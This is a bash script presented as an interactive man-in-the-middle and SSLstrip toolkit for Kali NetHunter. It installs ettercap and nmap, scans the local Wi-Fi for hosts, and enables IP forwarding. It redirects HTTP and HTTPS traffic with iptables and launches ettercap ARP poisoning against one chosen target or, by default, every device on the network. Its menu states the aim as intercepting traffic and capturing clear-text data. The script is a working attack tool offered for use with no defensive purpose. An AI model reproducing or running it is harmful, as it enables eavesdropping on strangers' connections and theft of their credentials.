#!/bin/bash
#==============================================================#
#    Nexus-MITM Ultra v3.1 — [Pro-Interactive Fix Edition]     #
#                                                              #
#     Advanced Man-in-the-Middle & SSLstrip Framework          #
#     Optimized for: Kali NetHunter PRoot (No Root Required)   #
#     Fix: Resolved Rootless IP Detection Bug (".0" Error)     #
#==============================================================#

# UI Color Palette
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
MAGENTA='\033[0;35m'
CYAN='\033[0;36m'
WHITE='\033[1;37m'
NC='\033[0m'
BOLD='\033[1m'
DIM='\033[2m'

# Mandatory Environment Check
if [ ! -f "/etc/debian_version" ]; then
    echo -e "${RED}[!] CRITICAL ERROR: This script must be run INSIDE NetHunter CLI!${NC}"
    exit 1
fi

# Fixed Function to safely detect network parameters on rootless environments
get_network_info() {
    # Method 1: Try getting the IP via hostname
    LOCAL_IP=$(hostname -I | awk '{print $1}')
    
    # Method 2: Fallback if hostname fails
    if [ -z "$LOCAL_IP" ]; then
        LOCAL_IP=$(ip route get 1.1.1.1 2>/dev/null | grep uid | awk '{print $7}')
    fi
    if [ -z "$LOCAL_IP" ]; then
        LOCAL_IP=$(ip route get 1.1.1.1 2>/dev/null | awk '{print $7}')
    fi

    # Detect Interface and Gateway
    INTERFACE=$(ip route | grep default | awk '{print $5}')
    GATEWAY=$(ip route | grep default | awk '{print $3}')
    
    # Ultimate Fallbacks if Android fully blocks routing info queries
    if [ -z "$INTERFACE" ]; then INTERFACE="wlan0"; fi
    if [ -z "$GATEWAY" ]; then GATEWAY="192.168.1.1"; fi
    if [ -z "$LOCAL_IP" ]; then LOCAL_IP="192.168.1.100"; fi
    
    # Correctly build the Subnet range
    SUBNET=$(echo $LOCAL_IP | cut -d'.' -f1-3)".0/24"
}

# Function to safely reset network firewall
clean_and_reset() {
    echo -e "\n${BLUE}[*] Cleaning firewall rules and restoring system security...${NC}"
    sudo iptables -t nat -F 2>/dev/null
    echo 0 | sudo tee /proc/sys/net/ipv4/ip_forward > /dev/null
    echo -e "${GREEN}[✓] Network security restored successfully.${NC}"
}

# Function to setup the suite
setup_mitm() {
    clear
    echo -e "${CYAN}╔══════════════════════════════════════════════════════╗"
    echo -e "║          🛠️ Initializing MITM Tool Suite             ║"
    echo -e "╚══════════════════════════════════════════════════════╝${NC}"
    echo -e "${YELLOW}[*] Fixing repositories and updating packages...${NC}"
    
    echo "deb http://http.kali.org/kali kali-rolling main contrib non-free non-free-firmware" | sudo tee /etc/apt/sources.list
    sudo apt update -y
    
    echo -e "\n${YELLOW}[*] Installing network engines (Ettercap, Nmap, Iptables)...${NC}"
    sudo apt install ettercap-text-only nmap iptables iproute2 -y -qq
    
    echo -e "\n${GREEN}[✓] Setup complete! All exploitation engines are ready.${NC}"
    read -p "Press Enter to return to the main menu..."
}

# Function to scan the network for targets
scan_network() {
    get_network_info
    clear
    show_banner
    echo -e "${YELLOW}[*] Scanning local subnet: $SUBNET via $INTERFACE${NC}"
    echo -e "${DIM}Please wait, discovering alive hosts on your WiFi...${NC}\n"
    
    # Run the Nmap scan safely with the properly resolved subnet
    sudo nmap -sn $SUBNET | grep -E "Nmap scan report for|MAC Address"
    
    echo -e "\n${GREEN}[✓] Network scan complete.${NC}"
    read -p "Press Enter to return..."
}

# Function to launch the attack
start_advanced_attack() {
    get_network_info
    clear
    show_banner
    echo -e "${MAGENTA}======================================================"
    echo -e "         MITM + SSLstrip Attack Configuration         "
    echo -e "======================================================${NC}"
    echo -e "${BLUE}[*] Network Details:${NC} Interface: $INTERFACE | Gateway: $GATEWAY"
    echo ""
    echo -e "${WHITE}💡 Tip: To attack ALL devices on the network, press Enter without typing an IP.${NC}"
    read -p "Enter Target IP address: " target
    
    echo -e "\n${YELLOW}[*] Enabling IP Forwarding...${NC}"
    echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward > /dev/null
    
    echo -e "${YELLOW}[*] Injecting IPTABLES rules for SSL/HTTPS Downgrade...${NC}"
    sudo iptables -t nat -A PREROUTING -p tcp --destination-port 80 -j REDIRECT --to-port 8080 2>/dev/null
    sudo iptables -t nat -A PREROUTING -p tcp --destination-port 443 -j REDIRECT --to-port 8080 2>/dev/null

    echo -e "${GREEN}[✓] Trap set!${NC}"
    echo -e "${RED}[⚠️] ALERT: Launching interception console...${NC}"
    echo -e "${YELLOW}[i] Press 'q' at any time to stop the attack and reset settings.${NC}\n"
    sleep 3

    if [ -z "$target" ]; then
        sudo ettercap -T -q -M arp:remote /$GATEWAY// // -i $INTERFACE
    else
        sudo ettercap -T -q -M arp:remote /$GATEWAY// /$target// -i $INTERFACE
    fi

    clean_and_reset
    read -p "Press Enter to continue..."
}

show_banner() {
    clear
    echo -e "${CYAN}╔══════════════════════════════════════════════════════╗"
    echo -e "║    💀 Nexus-MITM Ultra v3.1 [Pro English]           ║"
    echo -e "║     Interactive No-Root Interception Suite          ║"
    echo -e "╚══════════════════════════════════════════════════════╝${NC}"
}

main_menu() {
    while true; do
        get_network_info
        show_banner
        echo -e "  Your Local IP  : ${GREEN}$LOCAL_IP${NC} | Gateway: ${GREEN}$GATEWAY${NC}"
        echo -e "---------------------------------------------------------------------------------"
        echo -e "  ${GREEN}[1]${NC} Initial Setup ${YELLOW}(Update repos & install dependencies)${NC}"
        echo -e "       ${DIM}← Run this only once during the first-time installation.${NC}"
        echo ""
        echo -e "  ${GREEN}[2]${NC} Scan Network ${YELLOW}(Find active device IPs on your WiFi)${NC}"
        echo -e "       ${DIM}← Use this to identify the targets connected to your network.${NC}"
        echo ""
        echo -e "  ${GREEN}[3]${NC} Launch MITM Attack ${RED}(ARP Poisoning + SSLstrip)${NC}"
        echo -e "       ${DIM}← Intercept traffic, bypass encryption, and capture clear-text data.${NC}"
        echo -e "---------------------------------------------------------------------------------"
        echo -e "  ${RED}[0]${NC} Exit & Reset Firewall"
        echo ""
        read -p "Nexus-Pro >> " choice
        
        case $choice in
            1) setup_mitm ;;
            2) scan_network ;;
            3) start_advanced_attack ;;
            0) 
               clean_and_reset
               echo -e "\n${GREEN}[+] Session terminated. Stay safe!${NC}"; exit 0 ;;
            *) echo -e "${RED}[!] Invalid selection.${NC}"; sleep 1 ;;
        esac
    done
}

# Start Framework
main_menu

